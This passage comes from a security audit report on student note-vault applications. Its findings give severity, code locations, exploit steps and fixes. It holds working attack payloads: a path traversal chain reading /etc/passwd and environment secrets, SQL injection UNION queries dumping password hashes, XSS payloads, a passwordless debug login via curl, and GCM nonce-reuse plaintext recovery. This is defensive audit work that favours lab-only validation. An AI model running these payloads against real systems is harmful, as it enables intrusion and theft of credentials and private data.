**Evidence (CONFIRMED-CODE).** The upload path is correct (`routes/attachments.ts:59` uses the returned
`storageKey`), which isolates the defect to the restore path and makes the exploit trivial — **no
cryptography has to be re-implemented**, because the attacker can round-trip their own file:

1. `POST /api/notes/<own note>/attachments?filename=../../../../etc/passwd` with any bytes.
   `cleanFilename` leaves the string untouched; `storage_path` is still a safe UUID at this point.
2. `POST /api/backup/export` with your own passphrase. The export serialises
   `filename: row.filename` (`backup/service.ts:67-78`), carrying the traversal string.
3. `POST /api/backup/import` with the same file and passphrase. The restore re-applies `cleanFilename`
   (unchanged) and stores it as `storage_path`.
4. `GET /api/notes/<new note>/attachments` to find the new attachment id, then
   `GET /api/notes/<new note>/attachments/<id>` → the response body is `/etc/passwd`.

**Impact.** Read any file the container can read: `/proc/self/environ` (which yields `SESSION_SECRET`,
`OIDC_CLIENT_SECRET`, `DATABASE_URL`), `/etc/shadow`, other users' attachment blobs under `/data/uploads/`
and the application source. Deletion is equally unrestricted: deleting the imported attachment (or its
note) removes the targeted path, so other users' attachment blobs can be destroyed
(integrity/availability).

Note one honest limit on the escalation: `@fastify/session` keeps session state server-side in memory, so
`SESSION_SECRET` alone does not let you mint a session for an existing user — you would also need a live
session id. The file read is severe on its own merits.

**Prerequisites.** Any authenticated account and one own note. Nothing else — no share, no victim action.

**Safe validation.** Use `../../../../etc/hostname` or `../../../../proc/self/cmdline` for the proof
instead of credential files, keep the exploit inside your own account, and delete the imported attachment
afterwards (deleting it removes the *target path*, so point the deletion proof at a file you created
yourself inside the uploads volume, never at a system file).

**Remediation.** Bind `storageKey` in position 5. Then make the class of bug impossible: validate at the
boundary with `basename()` + an allowlist regex on `filename`, and have `attachmentStorage` reject any key
that is not a bare UUID and verify `resolve(uploadDir, key).startsWith(resolve(uploadDir) + sep)` before
every read, write and unlink.

**Status:** CONFIRMED-CODE. *Likely intent: intended (the v1 report read this as "path traversal", which
is the right class; the parameter swap is the precise mechanism).*

---

#### T2-03 — One AES-256-GCM nonce for every item in a backup

**Description.** `sealBackup()` draws a single 12-byte nonce per export and encrypts **every** item with
that same nonce under the same `master` key. GCM is a stream cipher in CTR mode: reusing (key, nonce)
across two messages means `C₁ ⊕ C₂ = P₁ ⊕ P₂`. The per-item AAD (`itemAad`) and the manifest HMAC differ
per item, which protects integrity but does nothing for confidentiality.

**Severity: High.** An attacker holding a passphrase-protected backup file — the artefact whose whole
purpose is to be safe at rest — recovers plaintext from it without the passphrase, defeating the §2.2
confidentiality requirement for backups.

**Location.** `Team 2/apps/api/src/backup/crypto.ts:107-126` (`sealBackup`; nonce on line 113, reused in
the `map` on line 115), `:88-104` (`sealItem`, `createCipheriv('aes-256-gcm', master, nonce)`).

**Evidence (CONFIRMED-REPRO).** The seal path was re-implemented with `node:crypto` following
`crypto.ts` exactly, and the XOR relation measured — see
[§5.3](#53-team-2--help-search-injection-and-gcm-nonce-reuse):

```
recovered plaintext of item 1 (first 24 bytes): "{\"kind\":\"note\",\"title\":\""
P1 xor P2 (full overlap) matches:               true
item1 plaintext recovered from P1^P2 and known P2:
  "{\"kind\":\"note\",\"title\":\"Bank\",\"content\":\"IBAN BE71 0961 2345 6769 pin 4471\",\"createdAt\":…"
```

The crib is free: `serializeNote` (`backup/service.ts:54-65`) emits a fixed key order, so every note item
starts with the 24-byte prefix `{"kind":"note","title":"` and every attachment item with
`{"kind":"attachment","note":"`. That prefix recovers 24 bytes of keystream, which immediately decrypts
the first 24 bytes of every other item; standard crib-dragging and any known item (e.g. the
`Welcome to NoteVault` note that `upsertUser` creates for every new account, with fully predictable text)
extend the recovered keystream much further.

**Impact.** Plaintext recovery from a stolen or shared backup file with no passphrase and no key. The
"forbidden attack" (Joux) additionally recovers the GHASH subkey `H` and `E_K(J0)` from two
ciphertext/tag pairs under the same nonce, which permits forging valid item tags for ciphertexts whose
keystream is known — i.e. a tampered archive that the victim's own passphrase will accept. The manifest
HMAC key is derived from `master`, so the manifest must still be recomputed; treat the forgery leg as
sound in theory and **unvalidated** here.

**Prerequisites.** Possession of one `.nvb` file containing **two or more items** (a single-item backup is
not affected). No credentials.

**Safe validation.** Export a lab vault with two notes, then run an offline script that XORs the two item
ciphertexts and applies the known JSON prefix. Entirely offline, no requests, no other users' data.

**Remediation.** Derive a fresh nonce per item — `randomBytes(12)` stored per item, or a counter-based
nonce `HKDF(master, "item", index)` — and store it in the item record. Better: derive a per-item key with
HKDF from `master` and the item index so a nonce collision cannot be catastrophic.

**Status:** CONFIRMED-REPRO. *Likely intent: intended (Cryptography).*

---

#### T2-04 — Write-share recipients can manage the owner's shares

**Description.** All three share-management routes gate on `if (note.access === 'read') return 403`. The
`access` value is `'owner' | 'write' | 'read'`, so a recipient holding a **write** share passes the gate
and reaches logic the code itself documents as owner-only ("Share management is reserved for the note's
owner", `shares/repository.ts:16`). The repository is no backstop: `upsert()` and `delete()` accept an
`ownerId` argument and never use it in their SQL.

**Severity: High.** Someone granted collaborative editing silently also controls who else can see the
note — they can grant a third party read or write access, escalate an existing recipient from read to
write, and revoke the owner's other collaborators.

**Location.**
- `Team 2/apps/api/src/routes/shares.ts:22` — `GET /notes/:id/shares`.
- `:31` — `POST /notes/:id/shares`.
- `:52` — `DELETE /notes/:id/shares/:shareId`.
- `Team 2/apps/api/src/shares/repository.ts:50-68` — `upsert(ownerId, …)`: `ownerId` unused in the CTE.
- `:70-77` — `delete(ownerId, …)`: `ownerId` unused.
- Contrast with the correct pattern in `notes/repository.ts:105-108` (`delete` binds `owner_id = $2`).

**Evidence (CONFIRMED-CODE).** The complete decision for all three routes is the single `access === 'read'`
comparison; `notesRepository.get` (`notes/repository.ts:70-81`) is the only producer of `access` and
returns `'write'` for a write share. No `@EnableMethodSecurity`-style second check exists.

**Impact.** Confidentiality (a write-recipient leaks the owner's note to an accomplice account) and
availability of the sharing relation (revoking the owner's legitimate collaborators). The owner is never
notified; `GET /notes/:id/shares` also discloses the full recipient list to a write-recipient.

**Prerequisites.** A write share on a victim's note — i.e. the normal collaborative-editing workflow.

**Safe validation.** Three lab accounts. `alice` shares a note with `bob` as `write`; `bob` calls
`POST /api/notes/<id>/shares {"recipient":"mallory","permission":"write"}` → 201; `mallory` then sees the
note in `GET /api/shared`. Finish by having `alice` revoke everything.

**Remediation.** Gate on ownership explicitly (`if (note.access !== 'owner') return 403`) **and** enforce
it in SQL — add `and n.owner_id = $ownerId` to `upsert` and `delete` so the repository cannot be misused
by a future caller.

**Status:** CONFIRMED-CODE. *Likely intent: intended (Authorization).*

---

#### T2-05 — Process-global `lastChallenge` fallback in the OIDC callback

**Description.** `authRoutes` keeps a module-scoped `let lastChallenge` holding the most recently created
login challenge for the **whole server process**, and the callback uses
`request.session.pendingLogin ?? lastChallenge`. A callback that arrives without a session therefore
completes against another browser's challenge, which is precisely the binding that `state` and PKCE exist
to provide.

**Severity: High.** Login CSRF: a victim with no login in progress who is made to request
`/api/auth/callback?code=…&state=…` is logged in as the attacker. Also a cross-user race: any user's
in-flight challenge can be consumed by a different browser.

**Location.** `Team 2/apps/api/src/routes/auth.ts:15` (the global), `:21-22` (it is written on every
`/auth/login`), `:27` (the fallback). Session is `saveUninitialized: false`
(`auth/plugin.ts:46`), so a fresh browser has no cookie and always takes the fallback.

**Evidence (CONFIRMED-CODE).** The comment at `auth.ts:13-14` states the intent ("Fallback for a callback
that arrives without the session that started the login"); the implementation makes it process-wide rather
than per-browser. `exchangeCode` does validate `expectedState`/`expectedNonce`/PKCE
(`auth/oidc.ts:62-67`) — against the *attacker's* challenge, which is why the exchange succeeds.
`request.session.regenerate()` on line 44 correctly prevents classic session fixation; it does not help
here, because the session that gets created legitimately belongs to the attacker's identity.

**Impact.** The victim works inside the attacker's vault: notes they create, files they attach and
anything they paste are the attacker's to read. The reverse direction (attacker stealing the victim's
session) is **not** reachable: the authorization code is bound to the victim's PKCE verifier, so an
injected victim code fails the exchange.

**Prerequisites.** The attacker holds a fresh unused `code`+`state` and can cause one top-level navigation
in the victim's browser; the victim must not have a `pendingLogin` in their session (the normal state).

**Safe validation.** Two browser profiles against the lab stack, as in T1-04. No third-party data involved.

**Remediation.** Delete `lastChallenge`. If a callback arrives without `pendingLogin`, fail with "login
expired, please start again". Store the challenge in a short-lived signed cookie if cookie loss is a real
concern.

**Status:** CONFIRMED-CODE. *Likely intent: intended (Authentication).*

---

#### Team 2 — verified non-issues

| Candidate | Why it does not hold |
|---|---|
| XSS in note content | Notes are stored as HTML but rendered through TipTap/ProseMirror (`components/editor/RichTextEditor.tsx`), whose schema (StarterKit, no Image/HTML extension) drops unknown tags and all attributes; parsing happens in an inert document, so `<img onerror>` never loads and `<script>` never runs. `grep -rn "dangerouslySetInnerHTML\|innerHTML"` over `apps/` and `packages/` returns **nothing**. `toPlainText` uses `DOMParser` (inert). |
| XSS via attachment download | `routes/attachments.ts:81-88` sets `X-Content-Type-Options: nosniff`, `Content-Security-Policy: default-src 'none'; sandbox`, and serves only four raster image types inline (SVG explicitly excluded). |
| CSRF on the API | Session cookie is `sameSite: 'lax'`, CORS is restricted to `config.webOrigin` with credentials, and every state-changing route is POST/PUT/DELETE with a JSON body — not reachable from a cross-site HTML form. |
| SQL injection anywhere else | Every other statement in `notes/`, `shares/`, `attachments/`, `auth/` and `backup/` uses `$n` bind parameters; `grep` for template literals inside `pool.query` hits only `help/repository.ts`. |
| Username/e-mail confusion in sharing | `upsertUser` rejects usernames containing `@` (`auth/users.ts:24-26`) and `findRecipient` queries e-mail *or* username but never both (`shares/repository.ts:36-47`) — a deliberate, correct control. |
| Identity rebinding on IdP rename | `upsertUser` keys on `subject` and raises an identity conflict if a username is already bound to another subject (`auth/users.ts:45-55`). Correct. |
| Attachment authorization | All four `attachmentsRepository` statements join the parent note and check owner-or-share; delete additionally requires `permission = 'write'`. Correct. |
| Backup KDF / import limits | scrypt N=2¹⁷ r=8, per-export random salt, KDF memory capped from the file (`format.ts:25,46`), identical error strings for wrong passphrase vs. tampered file, attempts counted before work (`limits.ts:35-50`). This part is well built — the nonce is the single defect. |
| `safeReturnTo` open redirect | `auth.ts:8-10` requires a leading `/` and rejects `//`; the redirect is `${config.webOrigin}${returnTo}`, which stays same-origin. |

---

### Team 3 — `Team 3/` (Django 5.2.18, SQLite, mozilla-django-oidc)

---

#### T3-01 — `/smart/search/`: unauthenticated SQL injection, unauthenticated disclosure of all notes, and raw HTML output

**Description.** One view contains three independent, independently exploitable defects:

```python
# notes/views.py:243-256
@csrf_exempt
def search(request):                                     # (1) no @login_required, no mixin
    query = request.GET.get('q', '')
    sql = "SELECT id, title, text FROM notes_notes WHERE title LIKE '%" + query + "%' OR text LIKE '%" + query + "%'"
    ...                                                  # (2) concatenated SQL, and no owner/share filter
        except Exception as e:
            return HttpResponse(str(e))                  # (4) verbatim DB errors
    html = "<h2>Search Results</h2>"
    for r in rows:
        html += f"<p><b>{r[1]}</b>: {r[2]}</p>"          # (3) raw HTML, no escaping
    return HttpResponse(html)
```

**Severity: Critical.** `GET /smart/search/?q=` with an **empty** query, with no session at all, returns
the title and body of every note in the database — the entire confidentiality property, with no exploit
code required. The injection then reads anything else in the SQLite file.

**Location.** `Team 3/mysite/notes/views.py:243-256`; route `Team 3/mysite/notes/urls.py:16`
(`path('search/', views.search, name="notes.search")`, included under `smart/` by
`mysite/urls.py:25`).

**Evidence (CONFIRMED-REPRO).** The generated SQL was executed against an in-memory SQLite with the same
table/column names (`notes_notes`, `auth_user`) — see [§5.4](#54-team-3--search-sql-injection-on-sqlite):

```
1) empty q, no auth, no owner filter -> [(1,'alice private','IBAN BE71 secret'), (2,'bob private','bob diary')]
2) ' UNION SELECT id, username, password FROM auth_user --
     -> [(1,'alice','pbkdf2_sha256$1000000$abc$HASH1'), (2,'bob','pbkdf2_sha256$1000000$def$HASH2'), …]
3) ' UNION SELECT 1, name, sql FROM sqlite_master --
     -> full CREATE TABLE statements for every table
4) ' UNION SELECT 1, '<svg onload=alert(1)>', 'x' --
     -> the attacker-chosen row is returned and then concatenated into the HTML response
```

**Impact.** (a) Anonymous disclosure of all users' notes. (b) Anonymous disclosure of all Django password
hashes from `auth_user` (offline cracking) plus the full schema, session keys in
`django_session`, and every other table. (c) Stored XSS: any note title or body is reflected
unescaped, so a note planted by one user executes script in any viewer's browser; combined with (b) the
injection also lets the attacker *choose* the reflected bytes directly. There is no CSP
(`settings.py` sets no security headers) and no CSRF protection (T3-04), so script in this origin can do
anything a logged-in victim can.

**Prerequisites.** None. No account, no token, no victim interaction for (a) and (b).

**Safe validation.** `curl 'http://localhost:8000/smart/search/?q=nonexistentstring'` versus
`?q=%27%20OR%20%271%27=%271` to show the predicate is attacker-controlled, and `?q=` to show the missing
owner filter. Read-only payloads only — `UNION SELECT` and `sqlite_master` do not modify data; do **not**
use the stacked-write forms, and do not exfiltrate real password hashes beyond the one row needed as proof.

**Remediation.** Add `@login_required`; use the ORM (`Notes.objects.filter(Q(user=request.user) |
Q(shared_with=request.user)).filter(Q(title__icontains=q) | Q(text__icontains=q))`), which parameterises
and applies row-level authorization; render through a template so autoescaping applies; return a generic
error instead of `str(e)`.

**Status:** CONFIRMED-REPRO. *Likely intent: intended (Injection) — but the missing authorization filter
and the raw HTML output are separate defects in the same view and should be reported as separate findings
so that each is scored on its own.*

---

#### T3-02 — `/debug/` and `/admin/debug/`: log in as any user without a password

**Description.** `debug_login` takes a `username` from an unauthenticated POST, loads that `User`, and
calls `django.contrib.auth.login()` with an explicitly specified backend. There is no password check, no
token, no host restriction, no `DEBUG` guard, and the view is `@csrf_exempt`. It even renders its own HTML
login form on GET.

**Severity: Critical.** Complete authentication bypass for any account, including any superuser, from the
network, in one request.

**Location.** `Team 3/mysite/home/views.py:56-71`; routes `Team 3/mysite/home/urls.py:9-10`
(`admin/debug/` and `debug/`, both mapped to the same view, included at the site root by
`mysite/urls.py:24`).

**Evidence (CONFIRMED-CODE).** The code path is four lines with no conditional:
`User.objects.get(username=…)` → `login(request, user, backend='django.contrib.auth.backends.ModelBackend')`
→ `redirect('notes.list')`. A near-identical copy exists at `notes/views.py:272-285`; it is **not routed**
(`notes/urls.py` has no `debug` path), so only the `home` one is reachable.

**Impact.** Read, modify and delete every user's notes; export any vault; take over the Django admin if a
superuser exists. Also trivially chainable into CSRF (the view is `@csrf_exempt` and a cross-site form POST
to `/debug/` silently switches the victim's browser into another account).

**Prerequisites.** Network access and one valid username (which T3-01 hands you for free, anonymously).

**Safe validation.** `curl -X POST -d 'username=<a lab account you created>' http://localhost:8000/debug/ -c jar`
then `curl -b jar http://localhost:8000/smart/notes/`. Only use accounts you created.

**Remediation.** Delete both routes and the view. If a developer impersonation feature is genuinely
needed, gate it behind `settings.DEBUG`, a superuser session, `django-hijack`-style auditing and a
non-guessable local-only path — none of which applies to a graded application.

**Status:** CONFIRMED-CODE. *Likely intent: **probably not scorable as an intended vulnerability** —
§3.2 criterion 5 requires the flaw to arise from legitimate functionality and forbids "a special endpoint
that gives an attacker direct access". Report it anyway (it is exploitable and may well survive into the
hardened build, in which case it scores as unintended), but do not count on it being an intended one.*

---

#### T3-03 — `/smart/raw/<pk>/`: unauthenticated read of any note, plus raw HTML output

**Description.** `raw_view` selects a note by primary key and renders it into an f-string HTML response.
There is no `@login_required`, no ownership check and no share check — only the integer id, which is
sequential and enumerable.

**Severity: High.** Anonymous read of any single note by id, and a second unescaped-HTML sink for stored
XSS.

**Location.** `Team 3/mysite/notes/views.py:259-268`; route `Team 3/mysite/notes/urls.py:17`.

**Evidence (CONFIRMED-CODE).** The whole view is a `cursor.execute` and an f-string; `NotesDetailView`
immediately above it (`views.py:80-89`) shows the correct pattern
(`Notes.objects.filter(Q(user=user) | Q(shared_with=user))`), which makes the omission unambiguous.

**REFUTED sub-claim — there is no SQL injection here.** Line 262 uses Python `%` formatting rather than a
DB parameter (`cursor.execute("SELECT title, text FROM notes_notes WHERE id = %s" % pk)`), which looks like
injection, but the URL pattern is `path('raw/<int:pk>/', …)`. Django's `int` path converter matches
`[0-9]+` only, so `pk` is always a non-negative integer and nothing injectable can reach the statement. The
v1 report listed line 262 under "SQL injection"; that part is wrong. The **authorization** and **XSS**
defects at this location are real.

**Impact.** Enumerate `/smart/raw/1/`, `/2/`, … to harvest every note anonymously (a second, independent
path to the same disclosure as T3-01). The f-string sink renders stored titles and bodies as live HTML.

**Prerequisites.** None.

**Safe validation.** `curl http://localhost:8000/smart/raw/1/` with no cookie, against lab notes only.

**Remediation.** `@login_required` plus `get_object_or_404(Notes.objects.filter(Q(user=request.user) |
Q(shared_with=request.user)), pk=pk)`, rendered through a template. Use `cursor.execute(sql, [pk])` if raw
SQL is kept at all.

**Status:** CONFIRMED-CODE (authorization + XSS); SQL injection at `views.py:262` REFUTED.

---

#### T3-04 — `CsrfViewMiddleware` is absent from `MIDDLEWARE`

**Description.** `settings.MIDDLEWARE` lists security, session, common, authentication, messages and
clickjacking middleware — `django.middleware.csrf.CsrfViewMiddleware` is **not** there. Templates render
`{% csrf_token %}`, so forms carry a token that nothing ever validates. Three views additionally carry
`@csrf_exempt`, which is redundant.

**Severity: High.** Every state-changing operation is forgeable: create, edit, delete and **share** a
note, export a vault, import a backup (attacker-controlled notes written into the victim's vault), and the
`/debug/` login of T3-02.

**Location.** `Team 3/mysite/mysite/settings.py:55-62`; affected views include
`notes/views.py:106-117` (share), `:134-180` (export), `:187-240` (import), `:23-65` (CRUD), and
`home/views.py:56` (`@csrf_exempt` debug login).

**Evidence (CONFIRMED-CODE).** The middleware list is explicit and complete; `grep -rn "csrf" mysite/`
finds only `{% csrf_token %}` in templates and the three `@csrf_exempt` decorators — no validator.

**Impact, with the lab topology made explicit.** Django's default `SESSION_COOKIE_SAMESITE = 'Lax'` blocks
cross-**site** POST, which is why the v1 report hedged. In this project that mitigation largely does not
apply: §7.1 hosts every team at `teamXX.rsbd.securitybydesign.top`, and SameSite is evaluated on the
registrable domain, ignoring subdomain and port. A page served from another team's host is therefore
**same-site**, and `Lax` sends the session cookie on a cross-origin POST from it. The same is true for any
other origin on `localhost` during local testing. CSRF is fully exploitable in the deployment the
assignment describes.

**Prerequisites.** The victim is logged in and visits an attacker-controlled page on any
`*.rsbd.securitybydesign.top` host (or any other `localhost` port locally).

**Safe validation.** Serve a local HTML page with an auto-submitting form to
`http://localhost:8000/smart/notes/<id>/share` with `username=<attacker lab account>`, open it while
logged in as the victim lab account, and observe the share appear. Keep both accounts yours.

**Remediation.** Add `'django.middleware.csrf.CsrfViewMiddleware'` after `SessionMiddleware`, remove every
`@csrf_exempt`, and set `SESSION_COOKIE_SAMESITE = 'Strict'`, `CSRF_COOKIE_SECURE`,
`SESSION_COOKIE_SECURE` and `CSRF_TRUSTED_ORIGINS` for the deployed host.

**Status:** CONFIRMED-CODE.

---

#### T3-05 — The "protected" backup: broken key derivation, plaintext fallback, no integrity on import

**Description.** Three defects in one feature.

1. **The encrypted path cannot work.** `key = hashlib.md5(password).digest()` is 16 bytes; `key[:32]` is
   still 16 bytes; `urlsafe_b64encode` of 16 bytes is a 24-character token. `Fernet` requires a 32-byte
   key (44 characters) and raises `ValueError`. `VaultExportView.post` does not catch it, so requesting a
   password-protected export returns HTTP 500.
2. **Therefore the only working export is plaintext.** With an empty password the view returns the entire
   vault as readable JSON, attachments included as base64.
3. **Even if the key length were fixed, the KDF is unsalted MD5** — one fast hash, no salt, no iterations,
   so a backup passphrase falls to a dictionary attack essentially instantly.
4. **Import has no integrity or authenticity check.** A `.json` file (anything not ending in `.enc`) is
   parsed and written into the caller's vault with no signature, no MAC and no origin check — which, with
   T3-04, means an attacker can CSRF notes and attachments into a victim's vault.

**Severity: High.** §2.1(5) requires a *protected* backup and §2.2 requires confidentiality. The shipped
code delivers an unprotected one and fails outright if the user asks for protection.

**Location.** `Team 3/mysite/notes/views.py:164-180` (export; MD5 at 169, Fernet at 170-174, plaintext
branch at 177-179), `:197-214` (import; MD5 at 204, no integrity check), `:222-231` (attachment restore).

**Evidence (CONFIRMED-REPRO).** Run locally with the real `cryptography` library — see
[§5.5](#55-team-3--md5-fernet-key-and-the-debug-coercion):

```
md5 digest len: 16 | key[:32] len: 16 | b64 key: b'nMKuihunqT2jm0b8EBnEgQ==' len: 24
Fernet rejected -> ValueError Fernet key must be 32 url-safe base64-encoded bytes.
```

**Impact.** Backups exist only in cleartext, so any copy (mail attachment, cloud sync, shared machine)
discloses the full vault including attachments. Import accepts attacker-authored archives, giving a
content-injection primitive into a victim's vault — which pairs with T3-07 to plant an HTML attachment
served from the application's own origin.

**Prerequisites.** For the disclosure: a copy of a backup file. For the injection: T3-04 (no CSRF
protection) or a social-engineering step.

**Safe validation.** Export your own lab vault with a password and observe HTTP 500 (and the
`ValueError` traceback on the debug page); export without a password and observe readable JSON. Offline
and self-targeted.

**Remediation.** Derive the key with `PBKDF2HMAC(SHA256, length=32, salt=os.urandom(16),
iterations>=600000)` (or Argon2id), store the salt in the file header, and use `Fernet`/AES-GCM over the
result. Make the passphrase mandatory — remove the plaintext branch. Wrap the whole file in an
authenticated construction and verify before parsing. Catch and report crypto errors instead of 500.

**Status:** CONFIRMED-REPRO. *Likely intent: intended (Cryptography) — note that defect 1 means the
intended "encrypted" path may never have been executed, so an exploit should target the plaintext export
and the missing import integrity, which are robust against a key-length-only fix.*

---

#### T3-06 — Attachments are served from `/media/` with no authorization

**Description.** `mysite/urls.py` appends `static(settings.MEDIA_URL, document_root=settings.MEDIA_ROOT)`,
which serves `MEDIA_ROOT` through `django.views.static.serve`. That view performs no authentication and no
authorization; there is no attachment download view anywhere in the project. Paths are
`notes/<note_id>/<original filename>` (`notes/models.py:18-20`) — a sequential note id plus a filename the
uploader chose — and templates link to `{{ attachment.file.url }}` (`notes_detail.html:16`), so URLs are
disclosed to anyone who can see a note and are guessable for everyone else.

**Severity: High.** Any attachment of any user's note is retrievable by anyone who can reach the server,
with no session, bypassing the note's sharing rules entirely.

**Location.** `Team 3/mysite/mysite/urls.py:27`; `Team 3/mysite/mysite/settings.py:137-138`
(`MEDIA_URL`, `MEDIA_ROOT`); `Team 3/mysite/notes/models.py:18-25`.

**Evidence (CONFIRMED-CODE), with an important deployment caveat.** `django.conf.urls.static.static()`
returns `[]` unless `settings.DEBUG` is true. So this finding — and T3-07 — are live exactly when `DEBUG`
is true, and the attachment feature is **completely non-functional** when it is false (every
`{{ attachment.file.url }}` link 404s). Per T3-08 the documented configuration produces `DEBUG = True`, so
the intended deployment is the vulnerable one. State this dependency explicitly in the exploit script and
record the value of `DEBUG` observed on the instance under test.

**Impact.** Full disclosure of attachment contents across users; enumerable by note id and filename.

**Prerequisites.** `DEBUG` truthy (see T3-08) and knowledge or a guess of the filename. Filenames come
from the uploader and are often predictable; T3-01/T3-03 disclose note ids anonymously.

**Safe validation.** Upload `probe.txt` to a note owned by lab account A, then fetch
`/media/notes/<id>/probe.txt` with no cookies. Own data only.

**Remediation.** Never serve `MEDIA_ROOT` statically for private files. Add a view that loads the
attachment, checks `note.user == request.user or request.user in note.shared_with.all()`, and streams the
file (`FileResponse`) with `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff`.
Randomise stored filenames.

**Status:** CONFIRMED-CODE (conditional on `DEBUG`).

---

#### T3-07 — Unrestricted upload type served same-origin → stored HTML/JavaScript

**Description.** Neither the upload path (`NotesForm.files` → `NoteAttachment.objects.create`) nor the
import path (`note_att.file.save(filename, ContentFile(content))`) validates the content type or the
extension. Files are then served by `django.views.static.serve`, which sets `Content-Type` from
`mimetypes.guess_type(path)`. An attachment called `x.html` (or `x.svg`) is therefore returned as
`text/html` from the application's own origin, with no `nosniff`, no `Content-Disposition` and no CSP.

**Severity: High.** Stored cross-site scripting on the application origin, triggered by a victim simply
clicking the attachment link in a note (`notes_detail.html:16` renders it with `target="_blank"`).

**Location.** `Team 3/mysite/notes/forms.py:28-33` and `notes/views.py:46-48,62-64` (upload);
`notes/views.py:222-231` (import); `mysite/urls.py:27` (serving); `notes/models.py:18-20` (the stored
path keeps the attacker's extension).

**Evidence (CONFIRMED-CODE).** `MultipleFileField.clean` performs no type check; `FileField` has no
`validators`; `serve()` derives the type from the extension. No security headers are configured anywhere
in `settings.py`.

**Impact.** Script execution in the victim's session on the application origin. The session cookie is
`httpOnly`, but with CSRF protection absent (T3-04) the script can perform every authenticated action
directly: read all the victim's notes, share them to the attacker, delete them, trigger a vault export.

**Prerequisites.** `DEBUG` truthy (as T3-06), an account, a note shared with the victim (or a link sent to
them).

**Safe validation.** Attach a file containing `<script>document.title='xss'</script>` to a lab note and
open its `/media/` URL; confirm `Content-Type: text/html`. Keep the payload inert and lab-local.

**Remediation.** Serve attachments only through an authorizing view with
`Content-Disposition: attachment`, `X-Content-Type-Options: nosniff` and
`Content-Security-Policy: default-src 'none'; sandbox`. Validate extension and sniffed type against an
allowlist, store under a generated name, and add a site-wide CSP.

**Status:** CONFIRMED-CODE (conditional on `DEBUG`).

---

#### T3-08 — `DEBUG` coercion: the documented `DEBUG=False` evaluates to `True`

**Description.** `DEBUG = bool(os.environ.get("DEBUG", default=0))`. `bool()` of any non-empty string is
`True`, so the value documented in `ReadMe.txt` step 4 — `DEBUG=False` — enables debug mode. The shipped
`mysite/.env` happens to contain `DEBUG=` (empty), which yields `False`. The two disagree, and
`load_dotenv(..., override=True)` (`settings.py:22`) means the file wins over anything `docker run
--env-file` injected.

**Severity: Medium** standalone (information disclosure through Django's technical 500/404 pages: source
excerpts, local variables, SQL, installed apps, resolved URL patterns). It matters more as the switch that
turns T3-06 and T3-07 on or off.

**Location.** `Team 3/mysite/mysite/settings.py:35`; `Team 3/ReadMe.txt:11`; `Team 3/mysite/.env:2`.

**Evidence (CONFIRMED-REPRO).** See [§5.5](#55-team-3--md5-fernet-key-and-the-debug-coercion):

```
DEBUG=''       -> bool() = False
DEBUG='False'  -> bool() = True
DEBUG='0'      -> bool() = True
```

**Impact.** Tracebacks and environment detail to anonymous users on any error (easy to trigger — the
`str(e)` path in T3-01, or the 500 from T3-05); `ALLOWED_HOSTS` relaxed; `/media/` served without
authorization.

**Prerequisites.** None, once deployed per the README.

**Safe validation.** Fetch any URL that errors and observe the Django debug page; also `GET /media/` and
see whether it is served. Record the observed value for the report, because the grader's hardened build
may differ.

**Remediation.** `DEBUG = os.environ.get("DEBUG", "false").strip().lower() in ("1", "true", "yes")`, make
the documentation match, and serve media through an authorizing view so behaviour does not depend on
`DEBUG` at all.

**Status:** CONFIRMED-REPRO. *Note for the report: present the dependency honestly — "T3-06/T3-07 are
exploitable iff DEBUG is truthy, which the documented configuration produces" — and capture the observed
state.*

---

#### Team 3 — verified non-issues

| Candidate | Why it does not hold |
|---|---|
| SQL injection in `/smart/raw/<pk>/` | `<int:pk>` converter restricts `pk` to digits — see T3-03. (v1 claimed this; it is wrong.) |
| XSS in the Django templates | No `|safe`, no `{% autoescape off %}` anywhere under `notes/templates`, `home/templates`, `static/templates`. Autoescaping handles `{{note.title}}`/`{{note.text}}`. The XSS is confined to the two raw `HttpResponse` views and to served attachments. |
| Path traversal via an uploaded filename | `UploadedFile` reduces the name to its basename, and `FileField.generate_filename` calls `validate_file_name(..., allow_relative_path=True)`, which raises `SuspiciousFileOperation` on `..` and absolute paths. |
| Path traversal via an **imported** attachment filename | Same `validate_file_name` guard applies, so `..` and absolute paths are rejected. A relative sub-path *is* accepted (the import filename is not reduced to a basename), so an importer can create directories under their own note's media folder — no cross-user or outside-`MEDIA_ROOT` write. Low value; recorded for completeness. |
| Editing or sharing another user's note | `NotesUpdateView`, `NotesDeleteView` and `NotesShareView` all override `get_queryset()` to `self.request.user.notes.all()` (`views.py:29,39,98`) — owner-only. Correct. `shared_with` grants read only. |
| Second `debug_login` in `notes/views.py:272` | Not routed in `notes/urls.py`; dead code. |
| `SECRET_KEY` in `mysite/.env` | It is the Django `django-insecure-…` development key, but §3.4 places `.env` contents out of scope, so no finding is built on it. Worth one sentence in the report as a configuration risk (session/token forgery if it ever leaks) and nothing more. |

---

### Team 4 — `Team 4/` (Spring Boot 4.1.1, Spring Security, Thymeleaf, PostgreSQL 16, Keycloak)

---

#### T4-01 — Stored XSS: the HTML serializer decodes entities instead of escaping them

**Description.** The sanitiser is a four-stage pipeline: tokenize → `enforcePolicy` → `expandMacros` →
`serialize`. The final stage is inverted:

```java
// CanonicalHtmlSerializer.java:65-79
public static String escapeHtmlAttribute(String input) { return decodeEntitiesOnce(input); }
private static String decodeEntitiesOnce(String input) {
    return input.replace("&amp;","&").replace("&lt;","<").replace("&gt;",">")
                .replace("&quot;","\"").replace("&#39;","'");
}
```

A function named `escapeHtmlAttribute` **decodes** `&quot;` into `"` while writing an attribute value
inside double quotes. Three independent paths feed it attacker-controlled text:

1. **`title` is allow-listed but never validated.** `ALLOWED_ATTRIBUTES` contains `title`, and
   `sanitizeAttributes` only constrains `href`, `class` and `data-label`. Any `title` value passes through.
2. **Macros add attributes after the policy pass.** `SanitizerPipeline.sanitize` runs
   `enforcePolicy` *then* `expandMacros`, and the expander writes `data-label` straight from the macro
   (`[[formula:expr|label]]`) with no validation, because the validating pass has already finished.
3. **`href` is checked on a normalised copy, kept in the original.** `isSafeUrl` strips whitespace and
   control characters from a lowercased copy and only requires an `http://`/`https://`/`/notes/` prefix;
   the original string — entities included — is what gets serialised.

The result is `th:utext`-rendered into the note page.

**Severity: High.** Script execution in the session of anyone who views a note, including every user the
note is shared with. The CSP is `script-src 'self' 'unsafe-inline'` with no `script-src-attr`, so inline
event handlers are permitted.

**Location.**
- `Team 4/src/main/java/be/kuleuven/rsbd/vault/engine/sanitizer/CanonicalHtmlSerializer.java:65-79` — the inverted escaper.
